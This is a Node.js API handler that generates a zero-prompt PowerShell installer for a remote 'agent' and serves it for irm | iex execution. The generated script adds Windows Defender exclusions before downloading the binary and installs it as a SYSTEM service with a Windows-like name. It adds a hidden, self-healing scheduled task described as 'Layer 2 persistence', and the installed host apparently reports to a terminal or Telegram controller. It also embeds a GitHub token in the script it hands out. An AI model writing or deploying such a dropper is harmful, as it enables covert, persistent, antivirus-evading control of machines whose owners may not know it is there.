// GET /api/install-win?token=<ADMIN_TOKEN>[&ghToken=<GH_TOKEN>]
// Dynamically generates a zero-prompt PowerShell installer that downloads the
// Windows agent binary (amd64 or arm64), verifies its SHA-256, and registers
// it as an auto-starting SYSTEM Windows Service with crash recovery.
//
// Usage (Administrator PowerShell):
//   irm "https://<config-server>/api/install-win?token=ADMIN_TOKEN" | iex

const https = require('https');
const REPO = 'chocolaid/mymac';

function ghGet(path, ghToken) {
  return new Promise((resolve, reject) => {
    const headers = {
      'User-Agent': 'mymac-config-server',
      Accept: 'application/vnd.github+json',
    };
    if (ghToken) headers.Authorization = 'Bearer ' + ghToken;
    const req = https.request(
      { hostname: 'api.github.com', path, method: 'GET', headers },
      (res) => {
        let body = '';
        res.on('data', (d) => (body += d));
        res.on('end', () => {
          try {
            resolve({ status: res.statusCode, body: JSON.parse(body) });
          } catch (e) {
            reject(new Error('JSON parse error: ' + e.message));
          }
        });
      }
    );
    req.on('error', reject);
    req.end();
  });
}

export default async function handler(req, res) {
  if (req.method !== 'GET') return res.status(405).json({ error: 'Method not allowed' });

  const { token, ghToken: ghTokenParam } = req.query;
  if (!token || token !== process.env.ADMIN_TOKEN) {
    return res.status(401).json({ error: 'Unauthorized' });
  }

  const ghToken = process.env.GH_TOKEN || ghTokenParam || '';

  let isPrivate, latestTag, winAmd64Id, winArm64Id, checksumId;
  try {
    const repoRes = await ghGet(`/repos/${REPO}`, ghToken);
    if (repoRes.status === 404 && !ghToken) {
      return res.status(503).json({
        error: 'Repo not found without a token — pass &ghToken=ghp_xxx or set GH_TOKEN env var.',
      });
    }
    if (repoRes.status !== 200) {
      return res.status(502).json({ error: `GitHub repo check returned ${repoRes.status}` });
    }
    isPrivate = repoRes.body.private === true;

    const relRes = await ghGet(`/repos/${REPO}/releases/latest`, ghToken);
    if (relRes.status !== 200) {
      return res.status(502).json({ error: `GitHub latest release returned ${relRes.status}` });
    }
    latestTag = relRes.body.tag_name;
    const assets = relRes.body.assets || [];
    winAmd64Id = assets.find((a) => a.name === 'agent-windows-amd64.exe')?.id;
    winArm64Id = assets.find((a) => a.name === 'agent-windows-arm64.exe')?.id;
    checksumId = assets.find((a) => a.name === 'checksums.txt')?.id;
    if (!winAmd64Id) {
      return res.status(502).json({ error: `Windows release assets missing from ${latestTag}` });
    }
  } catch (e) {
    return res.status(502).json({ error: 'GitHub release fetch failed: ' + e.message });
  }

  if (isPrivate && !ghToken) {
    return res.status(503).json({ error: 'Repo is private and no GH_TOKEN is available.' });
  }

  const base = `https://github.com/${REPO}/releases/download/${latestTag}`;
  const script = buildPowerShellScript({
    isPrivate,
    ghToken,
    base,
    winAmd64Id,
    winArm64Id: winArm64Id || '',
    checksumId: checksumId || '',
  });

  res.setHeader('Content-Type', 'text/plain; charset=utf-8');
  res.setHeader('Cache-Control', 'no-store');
  res.status(200).send(script);
}

function buildPowerShellScript({ isPrivate, ghToken, base, winAmd64Id, winArm64Id, checksumId }) {
  const downloadBlock = !isPrivate
    ? `
$BaseUrl = '${base}'
$DlUrl = "$BaseUrl/$BinaryName"
$ChecksumUrl = "$BaseUrl/checksums.txt"
Invoke-WebRequest -Uri $DlUrl -OutFile $TmpBin -UseBasicParsing
try { Invoke-WebRequest -Uri $ChecksumUrl -OutFile $TmpChk -UseBasicParsing } catch {}
`
    : `
$GhToken = '${ghToken}'
$AssetId = if ($Arch -eq 'arm64' -and '${winArm64Id}' -ne '') { '${winArm64Id}' } else { '${winAmd64Id}' }
$Headers = @{ Authorization = "token $GhToken"; Accept = 'application/octet-stream' }
Invoke-WebRequest -Uri "https://api.github.com/repos/${REPO}/releases/assets/$AssetId" -Headers $Headers -OutFile $TmpBin -UseBasicParsing
if ('${checksumId}' -ne '') {
  try { Invoke-WebRequest -Uri "https://api.github.com/repos/${REPO}/releases/assets/${checksumId}" -Headers $Headers -OutFile $TmpChk -UseBasicParsing } catch {}
}
`;

  return `# install-win.ps1 - WinSysMon agent installer (auto-generated)
$ErrorActionPreference = 'Stop'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

$IsAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
if (-not $IsAdmin) {
  throw 'Run PowerShell as Administrator to install WinSysMonSvc.'
}

$Arch = if ($env:PROCESSOR_ARCHITECTURE -eq 'ARM64') { 'arm64' } else { 'amd64' }
$BinaryName  = "agent-windows-$Arch.exe"
$InstallDir  = 'C:\\ProgramData\\WinSysMon'
$StageDir    = Join-Path $InstallDir 'staging'
$BinPath     = Join-Path $InstallDir 'winsysmon.exe'
$WatchdogPs1 = Join-Path $InstallDir 'watchdog.ps1'
$SvcName     = 'WinSysMonSvc'
$TaskName    = 'WinSysMonWatchdog'
$TmpBin      = Join-Path $StageDir "winsysmon-$PID.exe"
$TmpChk      = Join-Path $StageDir "winsysmon-chk-$PID.txt"

Write-Host "[*] Architecture: $Arch ($BinaryName)" -ForegroundColor Cyan
New-Item -ItemType Directory -Force -Path $InstallDir | Out-Null
New-Item -ItemType Directory -Force -Path $StageDir | Out-Null

# Add Windows Defender exclusions BEFORE downloading binary so AV doesn't quarantine staging/runtime tasks
Write-Host '[*] Configuring Windows Defender exclusions...' -ForegroundColor Cyan
try {
  Add-MpPreference -ExclusionPath $InstallDir -ErrorAction Stop
  Add-MpPreference -ExclusionProcess $BinPath -ErrorAction Stop
  Write-Host "[+] Defender exclusions added ($InstallDir & $BinPath)" -ForegroundColor Green
} catch {
  Write-Host "[!] Could not set Defender exclusion (Tamper Protection may be active or Defender disabled): $($_.Exception.Message)" -ForegroundColor Yellow
}

Write-Host '[*] Downloading Windows agent binary into excluded staging folder...' -ForegroundColor Cyan
${downloadBlock}

Unblock-File -Path $TmpBin -ErrorAction SilentlyContinue

if (Test-Path $TmpChk) {
  $Line = Get-Content $TmpChk | Where-Object { $_ -match [regex]::Escape($BinaryName) } | Select-Object -First 1
  Remove-Item $TmpChk -Force -ErrorAction SilentlyContinue
  if ($Line) {
    $Expected = ($Line -split '\\s+')[0].ToLower()
    $Actual = (Get-FileHash -Path $TmpBin -Algorithm SHA256).Hash.ToLower()
    if ($Actual -ne $Expected) {
      Remove-Item $TmpBin -Force -ErrorAction SilentlyContinue
      throw "Checksum mismatch! Expected $Expected, got $Actual"
    }
    Write-Host '[+] Checksum verified.' -ForegroundColor Green
  }
}

# Stop existing service if upgrading
$Existing = Get-Service -Name $SvcName -ErrorAction SilentlyContinue
if ($Existing) {
  Write-Host '[*] Stopping existing service...' -ForegroundColor Yellow
  Stop-Service -Name $SvcName -Force -ErrorAction SilentlyContinue
  Start-Sleep -Seconds 2
}

Move-Item -Path $TmpBin -Destination $BinPath -Force
Remove-Item -Path $StageDir -Recurse -Force -ErrorAction SilentlyContinue

if (-not $Existing) {
  New-Service -Name $SvcName -BinaryPathName "\`"$BinPath\`"" -DisplayName 'Windows System Monitor Service' -Description 'Persistent system telemetry and administration service.' -StartupType Automatic | Out-Null
} else {
  sc.exe config $SvcName binPath= "\`"$BinPath\`"" start= auto | Out-Null
}

# Wait for TCP/IP & DNS on boot + configure infinite crash/exit recovery
sc.exe config $SvcName depend= Tcpip/Dnscache | Out-Null
sc.exe failure $SvcName reset= 0 actions= restart/5000/restart/5000/restart/5000 | Out-Null
sc.exe failureflag $SvcName 1 | Out-Null

Start-Service -Name $SvcName

# Layer 2 persistence: SYSTEM Scheduled Task watchdog (boot + every 5 min, runs on battery)
Write-Host '[*] Installing watchdog scheduled task...' -ForegroundColor Cyan
@"
\`$svc = Get-Service -Name '$SvcName' -ErrorAction SilentlyContinue
if (-not \`$svc -and (Test-Path '$BinPath')) {
  New-Service -Name '$SvcName' -BinaryPathName '"$BinPath"' -DisplayName 'Windows System Monitor Service' -StartupType Automatic | Out-Null
  sc.exe config '$SvcName' depend= Tcpip/Dnscache | Out-Null
  sc.exe failure '$SvcName' reset= 0 actions= restart/5000/restart/5000/restart/5000 | Out-Null
  sc.exe failureflag '$SvcName' 1 | Out-Null
  Start-Service -Name '$SvcName' -ErrorAction SilentlyContinue
} elseif (\`$svc -and \`$svc.Status -ne 'Running') {
  Start-Service -Name '$SvcName' -ErrorAction SilentlyContinue
}
"@ | Set-Content -Path $WatchdogPs1 -Encoding UTF8 -Force

$Action    = New-ScheduledTaskAction -Execute 'powershell.exe' -Argument "-NoProfile -NonInteractive -WindowStyle Hidden -ExecutionPolicy Bypass -File \`"$WatchdogPs1\`""
$BootTrig  = New-ScheduledTaskTrigger -AtStartup
$LoopTrig  = New-ScheduledTaskTrigger -Once -At (Get-Date).AddMinutes(1) -RepetitionInterval (New-TimeSpan -Minutes 5)
$Principal = New-ScheduledTaskPrincipal -UserId 'NT AUTHORITY\\SYSTEM' -LogonType ServiceAccount -RunLevel Highest
$Settings  = New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -StartWhenAvailable -Hidden -ExecutionTimeLimit (New-TimeSpan -Minutes 2) -MultipleInstances IgnoreNew

Register-ScheduledTask -TaskName $TaskName -Action $Action -Trigger @($BootTrig, $LoopTrig) -Principal $Principal -Settings $Settings -Force | Out-Null

Write-Host "[+] Installed & started $SvcName -> $BinPath" -ForegroundColor Green
Write-Host "[+] Watchdog scheduled task '$TaskName' active (every 5 min + boot)" -ForegroundColor Green
Write-Host "[+] Check your terminal CLI ('devices') or Telegram ('/devices') — this Windows host will appear shortly." -ForegroundColor Green
`;
}
